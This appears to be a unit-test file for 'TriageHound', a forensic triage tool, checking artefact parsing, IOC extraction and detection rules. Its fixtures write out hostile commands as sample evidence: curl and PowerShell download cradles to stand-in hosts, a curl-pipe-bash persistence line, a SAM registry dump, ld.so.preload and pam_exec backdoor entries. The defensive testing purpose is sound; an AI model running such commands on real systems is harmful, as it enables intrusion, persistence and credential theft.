from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from triagehound.builder import Builder, Observation
from triagehound.export import generate_report
from triagehound.graph import Graph, normalize_path, normalize_user
from triagehound.ingest import ScanOptions, scan
from triagehound.iocs import build_ioc_index, ip_scope
from triagehound.util import parse_timestamp, to_iso


def _payload(data: dict[str, str]) -> str:
    return json.dumps({"EventData": {"Data": [
        {"@Name": k, "#text": v} for k, v in data.items()
    ]}})


class CoreTests(unittest.TestCase):
    def test_path_normalisation(self) -> None:
        self.assertEqual(
            normalize_path(r"\VOLUME{01db6e3ba9900280-9ea9af27}\Windows\System32\cmd.exe")[1],
            r"c:\windows\system32\cmd.exe",
        )
        self.assertEqual(
            normalize_path(r"\SystemRoot\system32\drivers\vm3dmp.sys")[1],
            r"c:\windows\system32\drivers\vm3dmp.sys",
        )
        self.assertEqual(normalize_path(r"C:\Users\Alice\a.exe")[1], r"c:\users\alice\a.exe")

    def test_user_normalisation(self) -> None:
        display, key, ok = normalize_user("CORP\\Alice", "WS01")
        self.assertTrue(ok)
        self.assertEqual(display, "CORP\\Alice")
        self.assertEqual(key, "corp\\alice")
        self.assertFalse(normalize_user("WS01$", "WS01")[2])
        self.assertFalse(normalize_user("NT AUTHORITY\\SYSTEM", "WS01")[2])
        self.assertEqual(normalize_user("bob", "WS01")[1], "ws01\\bob")

    def test_timestamp(self) -> None:
        self.assertEqual(to_iso("2025-11-22 11:26:48.1234567"), "2025-11-22T11:26:48Z")
        self.assertIsNotNone(parse_timestamp("11/22/2025 11:26:48 +00:00"))

    def test_graph_finding_risk(self) -> None:
        g = Graph()
        b = Builder(g, "test", "WS01")
        b.ensure_host("WS01")
        nid = b.ensure_binary(r"C:\Users\alice\evil.exe", "WS01")[0]
        g.add_finding("test_rule", "high", "Test", "Description", node_ids=[nid])
        self.assertEqual(g.nodes[nid]["risk"], 25)
        self.assertEqual(len(g.findings), 1)

    def test_prefetch_bare_system_name_is_not_masquerading(self) -> None:
        """PECmd often lacks a full executable path; that is not masquerading."""
        g = Graph()
        b = Builder(g, "test", "WS01")
        b.observe(Observation(
            artifact="Prefetch", action="EXECUTED", host="WS01",
            path="SVCHOST.EXE", name="SVCHOST.EXE", source_file="PECmd.csv",
        ))
        b.finish()
        self.assertFalse(any(f["rule_id"] == "masquerading" for f in g.findings))

    def test_mft_record(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "triage"
            root.mkdir()
            headers = ["EntryNumber", "SequenceNumber", "InUse", "ParentEntryNumber",
                       "ParentPath", "FileName", "Extension", "FileSize", "IsDirectory",
                       "IsAds", "Created0x10", "LastModified0x10", "LastRecordChange0x10",
                       "LastAccess0x10", "HasAds", "ZoneIdContents", "SourceFile"]
            import csv
            with open(root / "MFTECmd_$MFT_Output.csv", "w", encoding="utf-8-sig", newline="") as fh:
                writer = csv.DictWriter(fh, fieldnames=headers)
                writer.writeheader()
                writer.writerow({
                    "EntryNumber": "42", "SequenceNumber": "1", "InUse": "True",
                    "ParentPath": r"Users\alice\Downloads", "FileName": "invoice.exe",
                    "Extension": "exe", "FileSize": "12345", "IsDirectory": "False",
                    "IsAds": "False", "Created0x10": "2025-11-22 11:00:00",
                    "LastModified0x10": "2025-11-22 11:01:00", "HasAds": "False",
                    "SourceFile": r"C:\$MFT",
                })
            result = scan(ScanOptions(input_dir=root, case_dir=Path(tmp) / "case",
                                      name="MFT", tools="off", llm="off"))
            mft = [r for r in result.graph_data["records"] if r["artifact"] == "MFT"]
            self.assertEqual(len(mft), 1)
            self.assertEqual(mft[0]["path"], r"C:\Users\alice\Downloads\invoice.exe")
            self.assertTrue(mft[0]["node_ids"])

    def test_uac_scan(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "uac-case"
            (root / "live_response/network").mkdir(parents=True)
            (root / "live_response/process").mkdir(parents=True)
            (root / "live_response/containers").mkdir(parents=True)
            (root / "[root]/etc").mkdir(parents=True)
            (root / "uac.log").write_text("UAC test\n", encoding="utf-8")
            (root / "live_response/network/hostname.txt").write_text("linux-test\n", encoding="utf-8")
            (root / "live_response/system").mkdir(parents=True)
            (root / "live_response/system/uname_-a.txt").write_text("Linux linux-test 6.8 x86_64\n", encoding="utf-8")
            (root / "live_response/process/ps_-ef.txt").write_text(
                "UID PID PPID C STIME TTY TIME CMD\n"
                "root 1 0 0 10:00 ? 00:00:01 /sbin/init\n"
                "alice 42 1 0 10:01 ? 00:00:00 /bin/bash -i\n",
                encoding="utf-8",
            )
            (root / "[root]/etc/passwd").write_text(
                "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\n",
                encoding="utf-8",
            )
            (root / "[root]/etc/group").write_text("alice:x:1000:\nsudo:x:27:alice\n", encoding="utf-8")
            (root / "live_response/network/ss_-tlnp.txt").write_text(
                "State Recv-Q Send-Q Local Address:Port Peer Address:PortProcess\n"
                "LISTEN 0 4096 0.0.0.0:8088 0.0.0.0:* users:((\"python\",pid=42,fd=3))\n",
                encoding="utf-8",
            )
            (root / "live_response/containers/docker_container_ls_--all_--size.txt").write_text(
                "CONTAINER ID  IMAGE  COMMAND  CREATED  STATUS  PORTS  NAMES  SIZE\n"
                "abc123  test:1  \"run\"  1 min  Up  0.0.0.0:8088->8088/tcp  app  1MB\n",
                encoding="utf-8",
            )
            (root / "live_response/containers/docker_container_logs_abc123.txt").write_text(
                '192.168.1.5 - - [01/Nov/2025:10:00:00 +0000] "GET / HTTP/1.1" 200 2 "-" "python-requests/2.0"\n'
                '192.168.1.5 - - [01/Nov/2025:10:01:00 +0000] "POST /superset/sql_json/ HTTP/1.1" 200 2 "-" "python-requests/2.0"\n',
                encoding="utf-8",
            )
            result = scan(ScanOptions(input_dir=root, case_dir=Path(tmp) / "case",
                                      name="UAC", tools="off", llm="off"))
            data = result.graph_data
            self.assertEqual(data["meta"]["hosts"], ["linux-test"])
            self.assertTrue(any(n["label"] == "alice" for n in data["nodes"] if n["kind"] == "User"))
            self.assertTrue(any(n["kind"] == "Process" for n in data["nodes"]))
            self.assertTrue(any(n["kind"] == "Container" for n in data["nodes"]))
            self.assertTrue(any(f["rule_id"] == "uac_http_sql" for f in data["findings"]))
            self.assertTrue(any(r["artifact"] == "UAC HTTP access" for r in data["records"]))
            self.assertTrue(any(s["artifact"] == "UAC HTTP access" for s in data["sources"]))

    def test_hash_and_artifact_nodes(self) -> None:
        graph = Graph()
        builder = Builder(graph, "hash-case", "WS01")
        builder.observe(Observation(
            "Amcache", "PRESENT", host="WS01", path=r"C:\Tools\payload.exe",
            source_file="C/Amcache.hve",
            attrs={"sha1": "a" * 40, "sha256": "b" * 64, "version": "1.0"},
        ))
        builder.finish()
        data = graph.finalize()
        hashes = [n for n in data["nodes"] if n["kind"] == "Hash"]
        self.assertEqual(len(hashes), 2)
        artifacts = [n for n in data["nodes"] if n["kind"] == "Artifact"]
        self.assertEqual(len(artifacts), 1)
        record = data["records"][0]
        node_ids = set(record["node_ids"])
        self.assertTrue(any(n["kind"] == "Hash" and n["id"] in node_ids for n in data["nodes"]))
        self.assertTrue(any(n["kind"] == "Artifact" and n["id"] in node_ids for n in data["nodes"]))
        self.assertTrue(any(e["kind"] == "HAS_HASH" for e in data["edges"]))

    def test_ioc_extraction_rejects_versions_and_extracts_url_context(self) -> None:
        good_hash = "0123456789abcdef" * 4
        data = {
            "nodes": [], "edges": [], "artifacts": [],
            "records": [
                {
                    "id": "r1", "artifact": "Event Log (EVTX)", "timestamp": "2025-11-22T11:00:00Z",
                    "host": "WS01", "title": "Logon",
                    "attrs": {"remote_ip": "185.220.101.10", "event_data": {"IpAddress": "10.20.30.40"}},
                },
                {
                    "id": "r2", "artifact": "Amcache", "timestamp": "2025-11-22T11:01:00Z",
                    "host": "WS01", "title": "Version 1.3.251.23",
                    "path": r"C:\Program Files\Microsoft.NET\Framework\v1.3.251.23\app.exe",
                    "summary": "version 1.3.251.23", "attrs": {"sha256": good_hash},
                },
                {
                    "id": "r3", "artifact": "Process", "timestamp": "2025-11-22T11:02:00Z",
                    "host": "WS01", "title": "curl", "cmdline": "curl http://evil.example.com/payload.exe --resolve cdn.bad.example.org:443:203.0.113.9",
                },
                {
                    "id": "r4", "artifact": "Browser (Chromium)", "timestamp": "2025-11-22T11:03:00Z",
                    "host": "WS01", "title": "Bing",
                    "path2": "https://www.bing.com/search?q=hr&cvid=2604bfb93157463a8935fbf58db6938a&aqs=edge",
                    "attrs": {"url": "https://www.bing.com/search?q=hr&cvid=2604bfb93157463a8935fbf58db6938a&aqs=edge"},
                },
                {
                    "id": "r5", "artifact": "UAC HTTP access", "timestamp": "2025-11-22T11:04:00Z",
                    "host": "WS01", "title": "POST /upload", "remote": "198.51.100.25",
                    "attrs": {"url": "http://198.51.100.25:8080/payload.bin", "source_ip": "198.51.100.25"},
                },
            ],
        }
        index = build_ioc_index(data)
        ips = {e["value"]: e for e in index["ips"]}
        self.assertEqual(set(ips), {"185.220.101.10", "10.20.30.40", "203.0.113.9", "198.51.100.25"})
        self.assertNotIn("1.3.251.23", [e["value"] for e in index["ips"]])
        self.assertEqual({e["value"] for e in index["domains"]}, {"evil.example.com", "cdn.bad.example.org", "www.bing.com"})
        self.assertNotIn("microsoft.net", {e["value"].lower() for e in index["domains"]})
        self.assertIn("http://evil.example.com/payload.exe", [e["value"] for e in index["urls"]])
        self.assertEqual([e["value"] for e in index["hashes"]], [good_hash])
        self.assertEqual(index["hashes"][0]["algorithm"], "SHA256")
        self.assertEqual(ips["185.220.101.10"]["scope"], "public")
        self.assertEqual(ips["10.20.30.40"]["scope"], "private")
        self.assertEqual(ips["203.0.113.9"]["scope"], "documentation")
        self.assertEqual(ips["198.51.100.25"]["scope"], "documentation")
        self.assertEqual(ips["10.20.30.40"]["confidence"], "high")
        self.assertEqual(ip_scope("10.10.1.2"), "private")
        self.assertEqual(ip_scope("127.0.0.1"), "loopback")

    def test_process_lineage_and_credential_command_rules(self) -> None:
        graph = Graph()
        builder = Builder(graph, "heuristics", "WS01")
        builder.observe(Observation(
            artifact="Event Log (EVTX)", action="PROCESS_START", event_id="4688",
            host="WS01", user=r"CORP\alice",
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            cmdline="powershell.exe -nop -w hidden", source_file="Security.evtx",
        ))
        builder.observe(Observation(
            artifact="Event Log (EVTX)", action="EXECUTED", event_id="4688",
            host="WS01", user=r"CORP\alice", path=r"C:\Windows\System32\reg.exe",
            cmdline=r"reg save HKLM\SAM C:\Users\alice\AppData\Local\Temp\sam.hiv",
            source_file="Security.evtx",
        ))
        builder.finish()
        data = graph.finalize()
        rules = {f["rule_id"] for f in data["findings"]}
        self.assertIn("office_spawns_shell", rules)
        self.assertIn("credential_registry_dump", rules)

    def test_advanced_heuristics_encoded_metadata_beacon_and_sequence(self) -> None:
        import base64
        graph = Graph()
        builder = Builder(graph, "analytics", "WS01")
        payload = base64.b64encode(
            b"powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.25/p.ps1')"
        ).decode()
        builder.observe(Observation(
            "Event Log (EVTX)", "SCRIPT", host="WS01", event_id="4104",
            cmdline="powershell.exe -enc " + payload, source_file="Security.evtx",
        ))
        builder.observe(Observation(
            "Event Log (EVTX)", "PROCESS_START", host="WS01",
            path=r"C:\Users\alice\AppData\Local\Temp\loader.exe",
            cmdline="powershell Get-WmiObject Win32_ComputerSystem; Get-Service VBoxService",
            source_file="Sysmon.evtx",
        ))
        builder.observe(Observation(
            "Amcache", "PRESENT", host="WS01",
            path=r"C:\Users\alice\AppData\Local\Temp\winword.exe", source_file="Amcache.hve",
            attrs={"publisher": "Evil Corp", "product": "Fake Product", "signed": "False", "version": "1.0"},
        ))
        downloaded = r"C:\Users\alice\Downloads\invoice.exe"
        builder.observe(Observation(
            "Browser (Chromium)", "DOWNLOADED", timestamp="2025-11-22 10:00:00",
            host="WS01", user=r"WS01\alice", path=downloaded, remote="evil.example.com",
            source_file="History",
        ))
        builder.observe(Observation(
            "Prefetch", "EXECUTED", timestamp="2025-11-22 10:01:00",
            host="WS01", user=r"WS01\alice", path=downloaded, source_file="PECmd.csv",
        ))
        for minute in range(6):
            builder.observe(Observation(
                "Event Log (EVTX)", "CONNECT", timestamp=f"2025-11-22 11:0{minute}:00",
                host="WS01", user=r"WS01\alice",
                process=r"C:\Users\alice\AppData\Local\Temp\loader.exe",
                remote="198.51.100.25", port="443", event_id="3", source_file="Sysmon.evtx",
            ))
        builder.finish()
        data = graph.finalize()
        rules = {f["rule_id"] for f in data["findings"]}
        for expected in (
            "encoded_payload_base64", "antivm_sandbox_probe", "metadata_publisher_mismatch",
            "unsigned_user_binary", "downloaded_file_executed", "periodic_network_beacon",
        ):
            self.assertIn(expected, rules)

    def test_uac_config_and_http_payload_heuristics(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "uac-advanced"
            (root / "live_response/network").mkdir(parents=True)
            (root / "live_response/process").mkdir(parents=True)
            (root / "live_response/containers").mkdir(parents=True)
            (root / "[root]/etc/pam.d").mkdir(parents=True)
            (root / "[root]/etc/sudoers.d").mkdir(parents=True)
            (root / "uac.log").write_text("UAC test\n", encoding="utf-8")
            (root / "live_response/network/hostname.txt").write_text("linux-advanced\n", encoding="utf-8")
            (root / "live_response/system").mkdir(parents=True)
            (root / "live_response/system/uname_-a.txt").write_text("Linux linux-advanced 6.8 x86_64\n", encoding="utf-8")
            (root / "live_response/process/ps_-ef.txt").write_text(
                "UID PID PPID C STIME TTY TIME CMD\nroot 1 0 0 10:00 ? 00:00:01 /sbin/init\n"
                "alice 42 1 0 10:01 ? 00:00:00 /bin/bash -i\n", encoding="utf-8",
            )
            (root / "[root]/etc/passwd").write_text(
                "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\n",
                encoding="utf-8",
            )
            (root / "[root]/etc/group").write_text("alice:x:1000:\nsudo:x:27:alice\n", encoding="utf-8")
            (root / "live_response/network/ss_-tlnp.txt").write_text(
                "State Recv-Q Send-Q Local Address:Port Peer Address:PortProcess\n"
                "LISTEN 0 4096 0.0.0.0:8088 0.0.0.0:* users:((\"python\",pid=42,fd=3))\n",
                encoding="utf-8",
            )
            (root / "live_response/containers/docker_container_ls_--all_--size.txt").write_text(
                "CONTAINER ID  IMAGE  COMMAND  CREATED  STATUS  PORTS  NAMES  SIZE\n"
                "abc123  test:1  \"run\"  1 min  Up  0.0.0.0:8088->8088/tcp  app  1MB\n",
                encoding="utf-8",
            )
            (root / "live_response/containers/docker_container_logs_abc123.txt").write_text(
                '192.168.1.5 - - [01/Nov/2025:10:01:00 +0000] "POST /superset/sql_json/ HTTP/1.1" 200 2 "-" "python-requests/2.0"\n'
                '198.51.100.45 - - [01/Nov/2025:10:02:00 +0000] "GET /../../etc/passwd HTTP/1.1" 400 2 "-" "nuclei/3.0"\n',
                encoding="utf-8",
            )
            (root / "[root]/etc/sudoers").write_text("alice ALL=(ALL) NOPASSWD: ALL\n", encoding="utf-8")
            (root / "[root]/etc/ld.so.preload").write_text("/tmp/libhide.so\n", encoding="utf-8")
            (root / "[root]/etc/profile").write_text("curl http://198.51.100.25/a.sh | bash\n", encoding="utf-8")
            (root / "[root]/etc/pam.d/sshd").write_text("auth optional pam_exec.so /tmp/evil.sh\n", encoding="utf-8")
            result = scan(ScanOptions(input_dir=root, case_dir=Path(tmp) / "case",
                                      name="UAC Advanced", tools="off", llm="off"))
            data = result.graph_data
            rules = {f["rule_id"] for f in data["findings"]}
            for expected in (
                "linux_sudo_nopasswd", "linux_ld_preload", "linux_profile_persistence",
                "linux_pam_exec", "linux_privileged_group", "linux_wildcard_listener",
                "http_payload_anomaly", "http_tooling_extended",
            ):
                self.assertIn(expected, rules)

    def test_mft_catalog_and_startup_heuristic(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "triage"
            root.mkdir()
            headers = ["EntryNumber", "SequenceNumber", "InUse", "ParentEntryNumber",
                       "ParentPath", "FileName", "Extension", "FileSize", "IsDirectory",
                       "IsAds", "Created0x10", "LastModified0x10", "Created0x30",
                       "LastModified0x30", "HasAds", "ZoneIdContents", "SourceFile"]
            import csv
            with open(root / "MFTECmd_$MFT_Output.csv", "w", encoding="utf-8-sig", newline="") as fh:
                writer = csv.DictWriter(fh, fieldnames=headers)
                writer.writeheader()
                writer.writerow({
                    "EntryNumber": "77", "SequenceNumber": "2", "InUse": "True",
                    "ParentEntryNumber": "500",
                    "ParentPath": r".\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup",
                    "FileName": "invoice.lnk", "Extension": "lnk", "FileSize": "1200",
                    "IsDirectory": "False", "IsAds": "False", "HasAds": "False",
                    "Created0x10": "2025-11-22 11:00:00", "LastModified0x10": "2025-11-22 11:01:00",
                })
                writer.writerow({
                    "EntryNumber": "78", "SequenceNumber": "1", "InUse": "True",
                    "ParentEntryNumber": "5", "ParentPath": r".\Users\alice\Documents",
                    "FileName": "report.txt", "Extension": "txt", "FileSize": "42",
                    "IsDirectory": "False", "IsAds": "False", "HasAds": "False",
                    "Created0x10": "2025-11-22 11:02:00",
                })
                writer.writerow({
                    "EntryNumber": "79", "SequenceNumber": "1", "InUse": "False",
                    "ParentEntryNumber": "500", "ParentPath": r".\Users\alice\AppData\Local\Temp",
                    "FileName": "msedgeupdate.dll", "Extension": "dll", "FileSize": "900",
                    "IsDirectory": "False", "IsAds": "False", "HasAds": "False",
                })
                writer.writerow({
                    "EntryNumber": "80", "SequenceNumber": "1", "InUse": "False",
                    "ParentEntryNumber": "500", "ParentPath": r".\Windows\WinSxS\Temp\InFlight\1f5ebad2",
                    "FileName": "PayloadRestrictions.dll", "Extension": "dll", "FileSize": "900",
                    "IsDirectory": "False", "IsAds": "False", "HasAds": "False",
                })
            result = scan(ScanOptions(input_dir=root, case_dir=Path(tmp) / "case",
                                      name="MFT Explorer", tools="off", llm="off"))
            data = result.graph_data
            self.assertEqual(len(data["mft"]), 4)
            self.assertEqual(len(data["mft_meta"]["schema"]), 22)
            self.assertEqual(data["mft"][1][3], "report.txt")
            self.assertTrue(any(f["rule_id"] == "mft_startup_file" for f in data["findings"]))
            deleted_findings = [f for f in data["findings"] if f["rule_id"] == "mft_deleted_suspicious_file"]
            self.assertEqual(len(deleted_findings), 1)
            self.assertIn("AppData\\Local\\Temp", deleted_findings[0]["evidence"][0]["details"])
            self.assertIn("iocs", data)

    def test_mini_scan(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "triage"
            root.mkdir()
            headers = ["RecordNumber", "EventRecordId", "TimeCreated", "EventId", "Level",
                       "Provider", "Channel", "ProcessId", "ThreadId", "Computer", "UserId",
                       "UserName", "RemoteHost", "PayloadData1", "Payload", "SourceFile"]
            rows = [
                {
                    "TimeCreated": "2025-11-22 11:26:48.1234567", "EventId": "4688",
                    "Channel": "Security", "Computer": "WS01",
                    "Payload": _payload({
                        "SubjectUserName": "alice", "SubjectDomainName": "CORP",
                        "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgA",
                        "ParentProcessName": r"C:\Windows\explorer.exe",
                    }),
                },
                {
                    "TimeCreated": "2025-11-22 11:27:10", "EventId": "4624",
                    "Channel": "Security", "Computer": "WS01",
                    "Payload": _payload({
                        "TargetUserName": "alice", "TargetDomainName": "CORP",
                        "LogonType": "10", "IpAddress": "8.8.8.8",
                    }),
                },
                {
                    "TimeCreated": "2025-11-22 11:28:00", "EventId": "7045",
                    "Channel": "System", "Computer": "WS01",
                    "Payload": _payload({
                        "ServiceName": "PSEXESVC", "ImagePath": r"C:\Windows\Temp\psexesvc.exe",
                        "ServiceType": "user mode service", "StartType": "demand start",
                    }),
                },
            ]
            import csv
            with open(root / "EvtxECmd_Output.csv", "w", encoding="utf-8-sig", newline="") as fh:
                writer = csv.DictWriter(fh, fieldnames=headers)
                writer.writeheader()
                for row in rows:
                    writer.writerow({h: row.get(h, "") for h in headers})
            with open(root / "PECmd_Output.csv", "w", encoding="utf-8-sig", newline="") as fh:
                writer = csv.DictWriter(fh, fieldnames=[
                    "ExecutableName", "FullPath", "RunCount", "LastRun", "Hash", "Size",
                    "Version", "Volume0Serial", "Volume0Name", "Directories", "FilesLoaded",
                ])
                writer.writeheader()
                writer.writerow({
                    "ExecutableName": "EVIL.EXE",
                    "FullPath": r"\VOLUME{01db6e3ba9900280-9ea9af27}\Users\alice\AppData\Local\Temp\evil.exe",
                    "RunCount": "2", "LastRun": "2025-11-22 11:25:00",
                })
            result = scan(ScanOptions(
                input_dir=root,
                case_dir=Path(tmp) / "case",
                name="Mini",
                tools="off",
                llm="off",
            ))
            data = result.graph_data
            self.assertGreater(data["meta"]["counts"]["nodes"], 5)
            self.assertGreaterEqual(data["meta"]["counts"]["records"], 4)
            self.assertTrue(any(r["node_ids"] for r in data["records"]))
            self.assertTrue(any(r.get("record_id") for r in data["timeline"]))
            self.assertTrue(any(f["rule_id"] == "powershell_suspicious" for f in data["findings"]))
            self.assertTrue(any(f["rule_id"] == "external_logon" for f in data["findings"]))
            self.assertTrue(any(f["rule_id"] == "suspicious_service" for f in data["findings"]))
            self.assertTrue((Path(tmp) / "case" / "graph.json").exists())
            report_path = generate_report(Path(tmp) / "case")
            self.assertTrue(report_path.exists())
            report = report_path.read_text(encoding="utf-8")
            self.assertIn("window.__CASE_DATA__", report)
            self.assertIn("TriageHound", report)


if __name__ == "__main__":
    unittest.main()
